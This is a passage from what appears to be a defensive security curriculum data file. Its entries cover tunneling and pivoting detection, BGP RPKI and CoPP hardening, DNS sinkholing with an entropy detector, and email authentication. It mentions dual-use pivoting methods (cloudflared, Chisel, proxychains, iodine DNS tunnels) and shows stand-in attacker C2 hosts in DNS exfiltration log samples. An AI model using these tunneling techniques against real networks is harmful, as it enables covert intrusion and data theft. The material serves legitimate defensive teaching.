          "Running `cloudflared tunnel --url ssh://localhost:22` connects outbound to legitimate `*.argotunnel.com` IPs on `TCP/7844` or `443`, bypassing IP blocklists unless `cloudflared` execution and tunnel domains are blocked.",
      },
      {
        title: "Double-NAT / Multi-Hop Pivot Latency & Timeout Cascades",
        scenario:
          "Chaining two or three SOCKS hops across slow WAN links triggers default TCP/HTTP client timeouts in automated tools like BloodHound or Impacket.",
        mitigation:
          "Prefer TUN-based L3 pivoting (Ligolo-ng) for multi-hop engagements to avoid per-socket SOCKS serialization overhead, and monitor multi-hop latency shifts via JA4L on defense.",
        example:
          "Chaining `proxychains4` across two SOCKS hops (`jump1 -> jump2 -> 10.60.0.5`) adds 400ms per TCP setup, causing `bloodhound-python` LDAP queries to time out unless switched to a Ligolo-ng L3 TUN route.",
      },
    ],
    detection: [
      {
        source: "Egress proxy / Zeek ssl.log & http.log",
        signal:
          "Long-lived HTTP/1.1 101 WebSocket upgrades or TLS flows to raw IPs or uncategorized hosts with non-browser TLS fingerprints and steady bidirectional byte transfer.",
        example:
          "Zeek `http.log` + `conn.log`: `id.orig_h=10.10.20.15 id.resp_h=198.51.100.88 status_code=101 upgrade=\"websocket\" duration=7420.5s orig_bytes=841200 resp_bytes=12450000`.",
      },
      {
        source: "Host process & network telemetry (auditd / eBPF)",
        signal:
          "A single non-browser user-space process initiating outbound connections across multiple internal hosts or admin ports (SMB, RDP, WinRM, database ports) outside its service baseline.",
        example:
          "Sysmon/eBPF alert: `exe=\"/tmp/chisel\" pid=4812` opened `1` external socket (`198.51.100.88:443`) and `48` distinct internal sockets (`10.50.0.10-58` on `445,5432`) within 30 seconds.",
      },
      {
        source: "Internal DNS resolver / Zeek dns.log",
        signal:
          "Sustained high-entropy subdomain labels or disproportionate TXT/CNAME/NULL query volume toward one external base domain, indicating covert DNS tunneling.",
        example:
          "Zeek `dns.log`: `id.orig_h=10.10.20.15 qtype_name=TXT query=\"4f2a9c81e07b3d19a4f2c81e7701b49e.t.evil.test\"` repeating `180` unique subdomains/minute toward one apex domain.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Create a 3-host lab (External Attacker, Dual-Homed Pivot, Isolated Internal Target) and compare SSH `-D`, Chisel `R:socks`, and `iodine` DNS tunneling in Zeek conn.log/dns.log and auditd telemetry.",
      tools: ["chisel", "openssh", "zeek", "proxychains4"],
      verificationSteps: [
        "Verify `proxychains4 nmap -sT` reaches the isolated internal target only while the Chisel reverse tunnel is active.",
        "Inspect Zeek conn.log and ssl.log to identify the long-lived TLS connection and non-browser JA4 fingerprint.",
        "Apply `AllowTcpForwarding no` and `PermitTunnel no` in `sshd_config` plus an nftables egress block, confirming both SSH forwarding and Chisel dial-out fail.",
        "Evaluate the scoped Sigma rule against lab `ssh -D` and benign `cp -R` process events and confirm it triggers only on SSH forwarding.",
      ],
    },
    relatedIds: [48, 51, 54, 99],
  },
  {
    id: 53,
    slug: "53-bgp-route-security-copp",
    stageId: 3,
    title: "BGP Route Security & Control Plane Policing (CoPP)",
    type: "Defensive",
    difficulty: "Expert",
    summary:
      "Stop BGP (Border Gateway Protocol) prefix hijacks and route leaks. Apply RPKI (Resource Public Key Infrastructure) Route Origin Validation, IRR filters, BGPsec and ASPA, and CoPP (Control Plane Policing) to guard router CPUs.",
    mentalModel:
      "BGP trusts route reports from other networks. Without verification, any network can announce a /24 inside another /16 or leak transit routes. Global traffic then follows the wrong path. Router hardware forwards packets at terabit speed, but its control-plane CPU handles only thousands. CoPP filters flood traffic before it reaches the CPU.",
    instantExamples: {
      small:
        "A ROA binds `198.51.100.0/24` to `AS65010` (`maxLength=24`); when rogue `AS65999` announces `198.51.100.0/24`, `match rpki invalid` drops the hijack before best-path selection.",
      tricky:
        "Publishing a ROA for `198.18.0.0/16` with `maxLength=24` while announcing only the `/16` lets an attacker forge `AS_PATH: 65999 65010` for `198.18.42.0/24` and pass RPKI ROV as `Valid`.",
    },
    standards: [
      "RFC 6811 (RPKI Route Origin Validation)",
      "RFC 8205 (BGPsec) & draft-ietf-sidrops-aspa-verification",
      "RFC 9234 (BGP Route Leak Prevention and Detection)",
      "MANRS (Mutually Agreed Norms for Routing Security)",
    ],
    subtopics: [
      {
        title: "RPKI Route Origin Authorizations (ROAs) & Validation (ROV)",
        explanation:
          "Resource Public Key Infrastructure (RPKI) binds an IP prefix and maxLength to an authorized origin ASN via cryptographically signed ROAs published by Regional Internet Registries (ARIN, RIPE, APNIC). Edge BGP routers query local RPKI Relying Party validators (Routinator, StayRTR) via RTR (RFC 8210) and drop `Invalid` routes.",
        keyMechanism:
          "RPKI ROV evaluates (Prefix, PrefixLength <= MaxLength, Origin ASN) against signed ROAs and assigns Valid, Invalid, or NotFound states before best-path selection.",
        example:
          "Routinator pushes signed ROA `(198.51.100.0/24, maxLength=24, AS65010)` over RTR TCP `3323` to FRR; any update with origin `AS65999` or prefix `/25` evaluates `Invalid` and is dropped.",
      },
      {
        title: "Route Leak Prevention (IRR Filtering, Max-Prefix & RFC 9234 OTC)",
        explanation:
          "Even when the origin ASN is legitimate (RPKI Valid), a customer or peer can accidentally re-advertise routes learned from one upstream transit provider to another (a route leak). Strict IRR prefix-lists (bgpq4), maximum-prefix session limits, and RFC 9234 Only-to-Customer (OTC) attributes prevent leaks.",
        keyMechanism:
          "Checking AS-SET prefix filters on customer sessions and tagging transit-learned routes with OTC prevents customers from becoming accidental transit hairpins.",
        example:
          "Setting `local-role customer` tags transit routes with RFC 9234 `OTC=64512`, so if a customer accidentally re-advertises `AS64512`'s full table to peer `AS64520`, the peer rejects the leaked routes.",
      },
      {
        title: "BGP Session Hardening (GTSM / TTL Security & TCP-AO)",
        explanation:
          "To block off-path TCP RST injection and BGP session hijacking, external eBGP peers use Generalized TTL Security Mechanism (GTSM, RFC 5082, requiring TTL=255 for single-hop peers) combined with TCP Authentication Option (TCP-AO, RFC 5925) or strong MD5/keychain rotation.",
        keyMechanism:
          "GTSM drops any spoofed off-path packet whose TTL decremented below 255 in transit, neutralizing remote TCP reset attacks.",
        example:
          "With `ttl-security hops 1`, both peers send BGP packets with `TTL=255` and drop anything `<255`, so a spoofed off-path TCP `RST` arriving from 4 hops away (`TTL=251`) is discarded immediately.",
      },
      {
        title: "Control Plane Policing (CoPP) & Receive-Path Protection",
        explanation:
          "Control Plane Policing applies hierarchical QoS rate limiters strictly to traffic punted from the data-plane ASIC to the router's Route Processor CPU (BGP, OSPF, ICMP, SNMP, SSH, ARP). Critical routing protocols get guaranteed bandwidth while untrusted ICMP/TTL-expired floods are policed.",
        keyMechanism:
          "Hardware CoPP ACLs classify punted packets into priority queues (BGP/BFD high, management restricted, unknown/TTL-0 dropped) before CPU interrupt saturation.",
        example:
          "During a 10 Gbps `TTL=1` packet flood targeting router interface `203.0.113.2`, hardware CoPP caps `COPP-UNTRUST` at `512 kbps` while `COPP-ROUTING` reserves 10 Mbps for BGP keepalives from `203.0.113.1`.",
      },
    ],
    practicalExample: {
      title: "Enforcing RPKI ROV Drop Policy & Hierarchical CoPP on Edge BGP Routers",
      scenario:
        "An enterprise edge AS (AS 65010) deploys RPKI ROV with Routinator + FRRouting (FRR) to reject hijacked origin prefixes, pairs it with strict max-prefix/IRR ingress filters, and applies CoPP to protect BGP peering from control-plane floods.",
      vulnerableOrAttack: {
        language: "plaintext",
        filename: "bgp-unprotected.conf",
        code: `! Vulnerable FRR / IOS-style BGP configuration:
! Accepts any prefix from peer without RPKI validation, IRR prefix-list, or CoPP.
router bgp 65010
 bgp router-id 198.51.100.1
 neighbor 203.0.113.1 remote-as 64512
 !
 address-family ipv4 unicast
  neighbor 203.0.113.1 activate
 ! No RPKI ROV drop, no maximum-prefix limit, no GTSM ttl-security, no CoPP!`,
        annotation:
          "An unprotected BGP neighbor accepts more-specific hijacked /24 announcements and unbounded full-table leaks while leaving the router CPU exposed to punt floods.",
      },
      hardenedOrDefense: {
        language: "plaintext",
        filename: "bgp-rpki-copp.conf",
        code: `! Hardened FRRouting BGP with RPKI ROV, GTSM, Max-Prefix, and Route-Map Enforcement
rpki
 rpki polling_period 300
 rpki cache 10.99.0.25 3323 preference 1
!
router bgp 65010
 bgp router-id 198.51.100.1
 neighbor 203.0.113.1 remote-as 64512
 neighbor 203.0.113.1 local-role customer
 neighbor 203.0.113.1 ttl-security hops 1
 neighbor 203.0.113.1 password STRONG_ROTATED_KEY
 !
 address-family ipv4 unicast
  neighbor 203.0.113.1 maximum-prefix 950000 85 restart 15
  neighbor 203.0.113.1 route-map TRANSIT-IN in
!
route-map TRANSIT-IN deny 10
 match rpki invalid
!
route-map TRANSIT-IN permit 20
 match rpki valid
!
route-map TRANSIT-IN permit 30
 match rpki notfound
!
! --- Control Plane Policing (CoPP) summary ---
! class-map match-any COPP-ROUTING -> permit tcp host 203.0.113.1 eq bgp any & any eq bgp (police 10m)
! class-map match-any COPP-MGMT    -> permit tcp 10.99.0.0/24 any eq 22 (police 2m)
! class-map match-any COPP-UNTRUST -> match any (police 512k, drop excess ICMP/TTL-0)`,
        annotation:
          "Rejects RPKI-invalid routes, enables RFC 9234 OTC (`local-role customer`), enforces single-hop GTSM and max-prefix caps, and scopes CoPP BGP policing to explicit peer IPs.",
      },
      walkthrough: [
        "Deploy redundant local RPKI Relying Party validators (Routinator/StayRTR) inside the out-of-band management network and connect routers over RTR (TCP 3323).",
        "Create an explicit `deny` clause on `match rpki invalid` in every eBGP inbound route-map before accepting `valid` or `notfound` prefixes.",
        "Enable single-hop GTSM (`ttl-security hops 1`), TCP authentication, and `maximum-prefix` warnings/shutdown thresholds on eBGP peers.",
        "Test CoPP in dry-run/logging mode first so legitimate SNMP polling, NTP, and BFD control packets are never throttled during normal bursts.",
      ],
    },
    caveats: [
      {
        title: "RPKI ROV Validates Origin ASN Only, Not Full AS-Path Integrity",
        detail:
          "If an attacker prepends the victim's valid origin ASN onto a forged AS path (`AS_ATTK AS_VICTIM`), naive RPKI ROV evaluates the announcement as `Valid`. Full path defense requires BGPsec, ASPA (Autonomous System Provider Authorization), and IRR/peer route-leak filtering.",
        example:
          "Rogue `AS65999` advertises `198.51.100.0/24` with forged `AS_PATH: 65999 65010`; RPKI ROV checks only trailing origin `65010` and marks it `Valid` unless ASPA or IRR peer filters reject the forged neighbor.",
      },
      {
        title: "Overly Broad ROA `maxLength` Enables Sub-Prefix Hijacking",
        detail:
          "Publishing a ROA for `198.18.0.0/16` with `maxLength: 24` when only advertising the `/16` allows an attacker spoofing the origin ASN to hijack any unused `/24` inside that `/16` as RPKI-Valid. Always set `maxLength` strictly equal to the actually announced prefix lengths.",
        example:
          "An enterprise advertises `198.18.0.0/16` with a loose ROA `maxLength=24`, so an attacker announces more-specific `198.18.99.0/24` with spoofed origin `AS65010` and wins longest-prefix match globally as RPKI `Valid`.",
      },
      {
        title: "Aggressive CoPP Drops Can Tear Down BGP Hold Timers",
        detail:
          "If CoPP lumps BGP/BFD traffic into a shared best-effort ICMP/unknown policer, a DDoS flood can drop BGP keepalives and cause full routing table flaps.",
        example:
          "Putting BGP `TCP/179` inside the same `1 Mbps` catch-all CoPP class as ICMP lets a minor ping flood starve BGP keepalives for 90 seconds, expiring the Hold Timer and flapping the full table.",
      },
    ],
    edgeCases: [
      {
        title: "RPKI ROV Invalid Route Leak vs. Legitimate AS-Path Prepending",
        scenario:
          "A multi-homed partner shifts traffic away from a secondary link by prepending its own ASN (`65100 65100 65100`), which looks superficially anomalous in naive path-length checks, while an actual route leak re-advertises a transit provider's prefix (`Valid` origin, wrong valley-free relationship) or an incorrect sub-prefix triggers RPKI `Invalid`.",
        mitigation:
          "Never treat AS-path prepending as an attack; evaluate RPKI ROV strictly on origin+maxLength (`Invalid` = hard drop), enforce RFC 9234 OTC / IRR customer-cone filters to catch valid-origin route leaks, and alert on sudden `Invalid` announcements via BGPmon/Artemis.",
        example:
          "Partner `AS65100` sends `AS_PATH: 65100 65100 65100` for `198.51.100.0/24` on its backup circuit (legitimate traffic engineering, RPKI `Valid`), while customer `AS65200` re-advertising transit prefix `203.0.113.0/24` trips OTC/IRR filters.",
      },
      {
        title: "RPKI Validator Cache Outage (Fail-Open vs. Fail-Closed)",
        scenario:
          "Both local RPKI Relying Party validators crash or lose internet access to RIR TAL repositories, causing ROA caches to expire on edge routers.",
        mitigation:
          "Configure RTR cache lifetimes with sufficient grace periods, run at least two geographically diverse validators, and monitor validator freshness alerts before caches decay to `NotFound`.",
        example:
          "If both Routinator validators lose HTTPS reachability to RIR TALs and expire after 1 hour, FRR moves cached prefixes from `Valid` to `NotFound`; a broken route-map denying `NotFound` would blackhole the entire internet.",
      },
      {
        title: "CoPP Blocking Fragmented BGP or SNMP Bulk Responses",
        scenario:
          "Strict Layer 4 CoPP ACLs match only initial TCP/UDP port headers and inadvertently drop non-initial IP fragments destined for the router's management IP.",
        mitigation:
          "Enable BGP Path MTU Discovery (`neighbor <ip> transport path-mtu-discovery`) so BGP TCP MSS stays below interface MTU, and explicitly classify management/routing fragmentation behavior in CoPP testing.",
        example:
          "An `snmpbulkwalk` reply split into two IP fragments lacks UDP port `161` in fragment 2, so a strict L4 CoPP ACL drops the trailing fragment into `COPP-UNTRUST` and breaks monitoring until fragment handling is tuned.",
      },
    ],
    detection: [
      {
        source: "External BGP route monitors (RIPE RIS / RouteViews / ARTEMIS)",
        signal:
          "Unexpected origin ASN, more-specific sub-prefix announcement, or sudden AS-path shift for owned IP blocks indicating a prefix hijack or route leak.",
        example:
          "ARTEMIS alert: `hijack_type=S|0|- prefix=198.51.100.0/24 expected_origin=AS65010 observed_origin=AS65999 peers_seen=42` firing within 15 seconds of a hijack.",
      },
      {
        source: "Edge router BGP & RPKI telemetry (BMP / syslog)",
        signal:
          "Spikes in RPKI Invalid route drops, `maximum-prefix` threshold warnings, or RTR cache session disconnects to local validators.",
        example:
          "Router syslog: `%BGP-4-MAXPFX: Number of prefixes received from 203.0.113.1 reaches 807500 (85% of max 950000)` or `RPKI cache 10.99.0.25:3323 state=DOWN`.",
      },
      {
        source: "Router control-plane QoS counters (CoPP / SNMP)",
        signal:
          "Sustained drops in untrusted CoPP classes or rising Route Processor CPU utilization during floods while dedicated BGP/BFD classes stay drop-free.",
        example:
          "`show policy-map control-plane`: `Class COPP-UNTRUST exceeded 142890 packets (dropped)` while `Class COPP-ROUTING exceeded 0 packets` confirms CoPP absorbed a flood safely.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Spin up two FRRouting (FRR) containers and a local Routinator RPKI validator (or mock RTR server) in Containerlab, advertise a valid and an invalid hijacked prefix, and verify route-map rejection.",
      tools: ["frrouting", "routinator", "bgpq4", "containerlab"],
      verificationSteps: [
        "Run `show rpki prefix-table` in FRR vtysh to confirm ROAs are synced from the RTR cache.",
        "Announce a conflicting origin ASN for a covered ROA and verify `show ip bgp` drops the route as RPKI Invalid.",
        "Simulate an AS-path prepend using the authorized origin ASN and verify RPKI Valid still accepts legitimate traffic engineering.",
        "Verify `ttl-security hops 1` drops lower-TTL BGP probes and confirm CoPP counters police untrusted ICMP bursts without dropping BGP keepalives.",
      ],
    },
    relatedIds: [46, 51, 54, 92],
  },
  {
    id: 54,
    slug: "54-dns-filtering-registrar-hardening",
    stageId: 3,
    title: "DNS Filtering, Sinkholing & Domain Registrar Hardening",
    type: "Defensive",
    difficulty: "Intermediate",
    summary:
      "Block C2 and phishing domains with Protective DNS and Response Policy Zone sinkholes. Detect DNS tunneling with entropy analysis. Lock the domain registrar and certificate issuance with DNSSEC, CAA (Certification Authority Authorization) records, and EPP (Extensible Provisioning Protocol) registry locks.",
    mentalModel:
      "Every attack stage sends DNS queries before it opens a TCP connection. So Protective DNS (PDNS) blocks one channel that every attacker must use. The registrar and DNS zone sit above TLS and email security. An attacker who takes a registrar account can repoint MX and A records, get valid TLS certificates, and intercept all company traffic. EPP registry locks, DNSSEC, and CAA records stop that takeover.",
    instantExamples: {
      small:
        "Adding `evil-c2.example CNAME sinkhole.corp.local.` to RPZ rewrites an infected host's lookup to `10.20.0.99` -> C2 fails and the sinkhole logs the exact infected client IP.",
      tricky:
        "Firefox auto-upgrades to Cloudflare DoH over `TCP/443` and bypasses the corporate RPZ completely unless the internal resolver returns `NXDOMAIN` for canary domain `use-application-dns.net`.",
    },
    standards: [
      "CISA Protective DNS (PDNS) Guidance",
      "RFC 8659 (DNS Certification Authority Authorization - CAA)",
      "RFC 9364 / RFC 4033-4035 (DNSSEC)",
      "MITRE D3FEND D3-DNSAL (DNS Allowlisting) / D3-DNSDL (DNS Denylisting)",
    ],
    subtopics: [
      {
        title: "Protective DNS (PDNS), RPZ & Sinkholing",
        explanation:
          "Internal recursive resolvers (BIND, Unbound, PowerDNS Recursor, or cloud PDNS) enforce Response Policy Zones (RPZ) to block newly registered domains (NRDs <30 days), DGA malware domains, and threat-intel IOCs. Instead of merely returning NXDOMAIN, sinkholing rewrites malicious queries to an internal collector IP so SOC teams identify infected internal hosts immediately.",
        keyMechanism:
          "RPZ triggers rewrite DNS responses inside the resolver before returning an A/AAAA record, breaking malware C2 resolution and pinpointing the querying endpoint.",
        example:
          "An endpoint queries `update-cdn99.xyz` (registered 2 days ago); Unbound's RPZ rewrites the answer to `10.20.0.99`, cutting off C2 and firing an immediate host-infection alert.",
      },
      {
        title: "Detecting High-Entropy DNS Tunneling & DGA Queries",
        explanation:
          "Domain Generation Algorithms (DGAs) and DNS tunnels (dnscat2, Cobalt Strike DNS) generate statistically abnormal query patterns: high Shannon entropy in subdomains, long FQDN lengths (>50 chars), elevated NXDOMAIN ratios, and unusual TXT/NULL/CNAME record frequencies.",
        keyMechanism:
          "Scoring query length, label entropy, and NXDOMAIN burst rates per source IP detects covert DNS channels and unseeded DGA beacons without static domain feeds.",
        example:
          "`a9f3c812e04b7d1a90c2f81e44b71a03c9.c2.evil.test` (`len=34`, entropy `H=3.92`, `qtype=TXT`) stands out immediately against normal queries like `mail.example.org` (`H=2.58`, `qtype=A`).",
      },
      {
        title: "Bypass Prevention (Blocking Direct UDP/53, DoT & DoH)",
        explanation:
          "Protective DNS fails if browsers or implants bypass the corporate resolver using hardcoded `8.8.8.8`, DNS-over-TLS (TCP 853), or DNS-over-HTTPS (DoH) endpoints. Egress firewalls must drop direct port 53/853 except from approved internal resolvers and block well-known public DoH endpoints/canary domains.",
        keyMechanism:
          "Enforcing `use-application-dns.net` NXDOMAIN canary signaling and firewalling UDP/TCP 53+853 ensures all endpoints traverse the inspected internal resolver.",
        example:
          "Dropping outbound `UDP/53`, `TCP/53`, and `TCP/853` for every host except `10.20.0.53` blocks hardcoded `8.8.8.8` queries, while returning `NXDOMAIN` for `use-application-dns.net` disables Firefox DoH auto-upgrade.",
      },
      {
        title: "Domain Registrar Hardening, DNSSEC & CAA Records",
        explanation:
          "Authoritative zones must be shielded from account takeover and cache poisoning: require hardware-key MFA and EPP Registry Lock (requiring out-of-band phone/human verification at the registry before nameserver or transfer changes), sign zones with DNSSEC, and publish CAA records restricting which Certificate Authorities may issue certs for your domain.",
        keyMechanism:
          "CAA records (`0 issue \"letsencrypt.org\"`) compel compliant CAs to reject unauthorized certificate requests even if an attacker temporarily serves HTTP challenge files.",
        example:
          "Publishing `@ IN CAA 0 issue \"digicert.com; accounturi=https://acme.digicert.com/v2/account/12345\"` plus `0 issuewild \";\"` stops Let's Encrypt or another DigiCert account from issuing certs even if HTTP-01 is hijacked.",
      },
    ],
    practicalExample: {
      title: "RPZ Sinkholing, DNSSEC/CAA Zone Hardening & Entropy Tunnel Detection",
      scenario:
        "A security team deploys an internal Unbound/BIND RPZ sinkhole alongside strict authoritative zone CAA records, and writes a Zeek/Python detector for high-entropy DNS tunneling subdomains.",
      vulnerableOrAttack: {
        language: "plaintext",
        filename: "dns-exposed.zone",
        code: `; Vulnerable authoritative zone & recursive resolver posture:
$TTL 3600
@       IN SOA  ns1.lab.example. hostmaster.lab.example. 2026120101 7200 900 1209600 300
@       IN NS   ns1.lab.example.
@       IN A    198.51.100.10
; Missing CAA record: any trusted public CA may issue certs if validation is hijacked
; Missing DNSSEC (DS/RRSIG): vulnerable to on-path cache poisoning
; Missing RPZ and egress filtering: unrestricted recursive resolver forwards covert TXT queries:
;   a9f3c812e04b7d1a90c2f81e44b71a03c9.c2.attacker-dns.example  IN TXT`,
        annotation:
          "Missing CAA and DNSSEC weakens domain integrity, while an unmonitored recursive resolver without RPZ or egress controls permits high-entropy data exfiltration via TXT subdomains.",
      },
      hardenedOrDefense: {
        language: "python",
        filename: "dns_tunnel_and_zone.py",
        code: `# 1. Authoritative Zone CAA & Canary Signals (bind zone snippet):
# @ IN CAA 0 issue "digicert.com; accounturi=https://acme.digicert.com/v2/account/12345"
# @ IN CAA 0 issuewild ";"
# @ IN CAA 0 iodef "mailto:security-alerts@example.org"
# (Plus registrar EPP ServerTransferProhibited / ServerUpdateProhibited locks + DNSSEC)

# 2. High-entropy DNS tunnel detector analyzing Zeek dns.log JSON lines
import json
import math
from collections import Counter

def shannon_entropy(s: str) -> float:
    counts = Counter(s)
    total = len(s)
    return -sum((c / total) * math.log2(c / total) for c in counts.values()) if total else 0.0

def scan_dns_record(line: str) -> None:
    rec = json.loads(line)
    query = rec.get("query", "").rstrip(".")
    qtype = rec.get("qtype_name", "")
    labels = query.split(".")
    if len(labels) < 3:
        return
    sub = ".".join(labels[:-2])
    entropy = shannon_entropy(sub)
    if len(sub) > 40 and entropy > 3.8 and qtype in {"TXT", "CNAME", "NULL", "A"}:
        print(f"[DNS-TUNNEL] src={rec.get('id.orig_h')} qtype={qtype} len={len(sub)} H={entropy:.2f} q={query[:64]}")`,
        annotation:
          "Combines CA-pinned CAA records (including ACME accounturi binding and wildcard denial) with Shannon-entropy screening of subdomain labels in Zeek dns.log.",
      },
      walkthrough: [
        "Enable EPP Registry Lock and FIDO2 hardware MFA at the domain registrar, then sign the authoritative zone with DNSSEC.",
        "Publish CAA records specifying exact approved CAs (ideally scoped to your `accounturi`) and `issuewild \";\"` if wildcards are disallowed.",
        "Deploy RPZ sinkholing on internal resolvers and block direct outbound UDP/TCP 53, TCP 853 (DoT), and known DoH resolvers at the perimeter firewall.",
        "Stream Zeek `dns.log` to SIEM/Python analyzers to alert on long (>40 char), high-entropy (>3.8 bits) subdomain queries and NXDOMAIN spikes.",
      ],
    },
    caveats: [
      {
        title: "Sinkholing HTTPS Traffic Hits Certificate Validation Errors Unless Expected",
        detail:
          "If a sinkhole replies with an internal IP on port 443, malware using TLS certificate pinning will disconnect cleanly, while browser users see confusing TLS warnings. Use a dedicated sinkhole IP that logs SYN packets cleanly (or serves an HTTP 80 warning page) without attempting fake TLS interception.",
        example:
          "Rewriting `evil-c2.example` to a sinkhole presenting a self-signed cert triggers alarming browser warnings on benign clicks and makes pinned malware drop at `ClientHello`; logging the `TCP/443` SYN cleanly avoids fake-TLS breakage.",
      },
      {
        title: "Legitimate Cloud Telemetry & Anti-Spam Lookups Have High Entropy",
        detail:
          "Services like Spamhaus RBLs, DKIM/SPF selectors, CDN cache-busters, and EDR telemetry encode hashes in subdomains. Always maintain an allowlist of known base domains (`*.akadns.net`, `*.sophosxl.net`) before alerting on entropy alone.",
        example:
          "A raw `entropy > 3.8` alert floods the SOC with Spamhaus queries (`10.100.51.198.zen.spamhaus.org`) and Sophos hash lookups (`4e8f9a1c...sophosxl.net`) until trusted apex domains are allowlisted.",
      },
      {
        title: "CAA Records Protect Honest CAs Only When Checked at Issuance",
        detail:
          "CAA does not revoke already-issued certificates and does not stop a rogue/untrusted CA; pair CAA with active Certificate Transparency (CT) monitoring.",
        example:
          "Adding `0 issue \"digicert.com\"` today does not revoke a wildcard certificate issued yesterday by another CA; active CT log monitoring is still required to spot pre-existing or rogue certs.",
      },
    ],
    edgeCases: [
      {
        title: "Browser DoH Auto-Upgrade Bypassing Corporate DNS Filters",
        scenario:
          "Modern Chrome, Edge, and Firefox automatically upgrade to DNS-over-HTTPS (DoH) if the OS resolver matches a known provider or if DoH isn't explicitly signaled off.",
        mitigation:
          "Configure internal resolvers to return NXDOMAIN for `use-application-dns.net` (Firefox) and `mask.icloud.com` / `mask-h2.icloud.com` (Apple Private Relay), enforce enterprise browser policy disabling DoH, and block top DoH IP/SNI endpoints at the egress proxy.",
        example:
          "A macOS laptop with iCloud Private Relay enabled tunnels DNS through `mask.icloud.com` over HTTP/3, bypassing internal RPZ until the resolver returns `NXDOMAIN` for `mask.icloud.com` and `mask-h2.icloud.com`.",
      },
      {
        title: "DNSSEC Validation Failure Causes Complete Domain Blackout",
        scenario:
          "Rotating authoritative DNS providers or letting an RRSIG/KSK rollover fall out of sync with the parent DS record causes every validating resolver (Google, Cloudflare, corporate Unbound) to return SERVFAIL.",
        mitigation:
          "Follow strict DS-before-DNSKEY/DNSKEY-before-DS rollover timers, monitor DNSViz/Zonemaster continuously, and test migrations with short TTLs before changing nameservers.",
        example:
          "Migrating `example.org` to a new DNS host without removing the old parent `DS` record first causes `8.8.8.8` and `1.1.1.1` to return `SERVFAIL` (`EDE 6: DNSSEC Bogus`) for every record, taking web and email offline.",
      },
      {
        title: "CNAME Cloaking Bypassing Simple Domain Blocklists",
        scenario:
          "First-party tracking or phishing domains resolve via a CNAME chain (`metrics.legit-site.com -> tracker.malicious.example`) that evades naive query-name-only blocklists.",
        mitigation:
          "Use full recursive RPZ evaluation (`qname-wait-recurse yes` in BIND so QNAME rules inspect every CNAME target in the chain) paired with `rpz-ip` and `rpz-nsdname` triggers.",
        example:
          "A host queries `metrics.legit-site.com` (unlisted), which CNAMEs to `c2.blocked.example`; BIND misses the block unless `qname-wait-recurse yes` evaluates RPZ rules against every CNAME target.",
      },
    ],
    detection: [
      {
        source: "Internal recursive DNS / RPZ sinkhole logs",
        signal:
          "Any internal host resolving a sinkholed IOC or newly registered domain, or sustained NXDOMAIN bursts indicating DGA lookups.",
        example:
          "BIND RPZ log: `client 10.20.4.31#51902: rpz QNAME Local-Data rewrite evil-c2.example via evil-c2.example.rpz.corp -> 10.20.0.99`.",
      },
      {
        source: "Zeek dns.log / DNS telemetry analytics",
        signal:
          "Long, high-entropy subdomain labels or elevated TXT/NULL/CNAME query rates from one endpoint to a single external apex domain.",
        example:
          "Zeek `dns.log`: `id.orig_h=10.20.4.31 qtype_name=TXT query=\"a9f3c812e04b7d1a90c2f81e44b71a03c9.c2.evil.test\" rcode_name=NOERROR` (`sub_len=44, H=4.11, 210 queries/5m`).",
      },
      {
        source: "Registrar audit logs & Certificate Transparency monitors",
        signal:
          "Unauthorized nameserver, DS/DNSKEY, or CAA changes, removal of EPP registry locks, or unexpected certificate issuance outside declared CAA policies.",
        example:
          "Registrar audit log: `event=EPP_STATUS_CHANGE domain=example.org removed=serverUpdateProhibited actor=api-key-02` or Cert Spotter alert for `issuer=\"ZeroSSL\"` violating `CAA`.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Configure an Unbound or BIND9 local resolver with an RPZ sinkhole file and `use-application-dns.net` canary, test DNS lookup rewriting, and run the entropy detector against simulated `iodine`/`dnscat2` traffic.",
      tools: ["unbound", "bind9", "dig", "zeek"],
      verificationSteps: [
        "Verify a sinkholed test domain resolves to the internal sinkhole IP while logging the exact querying client IP.",
        "Query `dig +dnssec CAA example.org` to inspect CAA `issue` / `issuewild` tags and DNSSEC AD validation flags.",
        "Generate 20 synthetic 60-character base32 subdomain queries and confirm the Zeek entropy script flags them above H > 3.8.",
        "Confirm `use-application-dns.net` returns NXDOMAIN on the lab resolver and verify firewall rules block direct port 53/853 egress while allowing queries via the internal resolver.",
      ],
    },
    relatedIds: [46, 49, 51, 55],
  },
  {
    id: 55,
    slug: "55-email-authentication-transport-stack",
    stageId: 3,
    title: "Email Authentication & Transport Stack (SPF, DKIM, DMARC, ARC, MTA-STS, TLS-RPT, BIMI)",
    type: "Defensive",
    difficulty: "Intermediate",
    summary:
      "Stop domain spoofing and Business Email Compromise. Block STARTTLS downgrade attacks. Combine SPF (Sender Policy Framework) IP allowlists, DKIM (DomainKeys Identified Mail) signing, DMARC `p=reject`, ARC (Authenticated Received Chain) for forwarding, MTA-STS, TLS-RPT reporting, and BIMI brand marks.",
    mentalModel:
      "Basic SMTP does not verify senders. It sets up encryption with plaintext STARTTLS, so an attacker can forge the `From:` header or strip the TLS upgrade. Modern email protection uses two stacks. An identity stack proves the `From:` domain matches an authenticated mail path: SPF, DKIM, DMARC, with ARC keeping that trust through forwarders. A transport stack, MTA-STS plus TLS-RPT, stops the downgrade attacks.",
    instantExamples: {
      small:
        "Publishing `_dmarc.example.org TXT \"v=DMARC1; p=reject; sp=reject;\"` makes receiving gateways drop a spoofed `From: ceo@example.org` sent from an attacker SMTP relay.",
      tricky:
        "Adding one extra SaaS `include:` pushes SPF to 11 DNS lookups -> receivers return `PermError` (broken), while leaving `l=` in a DKIM signature lets an attacker append phishing HTML to one validly signed mail.",
    },
    standards: [
      "RFC 7208 (SPF) & RFC 6376 (DKIM)",
      "RFC 7489 (DMARC) & RFC 8617 (ARC)",
      "RFC 8461 (MTA-STS) & RFC 8460 (TLS-RPT)",
      "BIMI Group Specification (VMC / CMC)",
    ],
    subtopics: [
      {
        title: "SPF (Envelope Authorization) & DKIM (Message Cryptographic Integrity)",
        explanation:
          "SPF publishes authorized sending IP ranges in DNS TXT records for the SMTP `MAIL FROM` (Return-Path) domain, bounded strictly to a maximum of 10 DNS lookups (RFC 7208). DKIM signs immutable message headers and body hashes using an asymmetric private key (RSA-2048 or Ed25519) verified via a public key published at `<selector>._domainkey.<domain>`.",
        keyMechanism:
          "SPF binds the connecting IP to the hidden Return-Path, whereas DKIM binds a cryptographic signature to the message body and headers that survives simple forwarding.",
        example:
